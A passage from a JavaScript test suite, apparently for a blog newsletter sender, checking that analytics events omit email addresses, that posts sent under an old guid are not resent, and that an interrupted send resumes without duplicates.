      assert.doesNotMatch(JSON.stringify(event), /@/);
    }
    assert.deepEqual(failed.map((e) => e.properties), [{ guid: GUID, reason: 'invalid_recipient' }]);
    assert.deepEqual(sent.find((e) => e.event === 'blog_newsletter_sent').properties.failed, 3);
  });

  it('a post sent under its old address counts as sent under its new id, and a half-done send carries over', () => {
    const id = 'x';
    const b = (extra) => JSON.stringify({ guid: id, legacy_guid: GUID, subject: 'S', html: '<p>{{UNSUBSCRIBE_URL}}</p>', text: 't', url: 'u', ...extra });
    const sendId = (ctx) => json(ctx.doPost(req({ action: 'send_post', sig: sign(b()) }, b())));
    const sentBefore = load(readers(2));
    sentBefore.rec.props[`sent_guid:${GUID}`] = '1';
    assert.equal(sendId(sentBefore).skipped, 'already_sent');
    assert.deepEqual(sentBefore.rec.mails, []);
    const halfway = load(readers(3));
    halfway.rec.props[`send_progress:${GUID}`] = 'r0@x.io';
    assert.deepEqual(sendId(halfway), { ok: true, sent: 2, failed: 0, skipped_already_sent: 1 });
    assert.ok(halfway.rec.props['sent_guid:x']);
    assert.equal(`send_progress:${GUID}` in halfway.rec.props, false);
  });
});
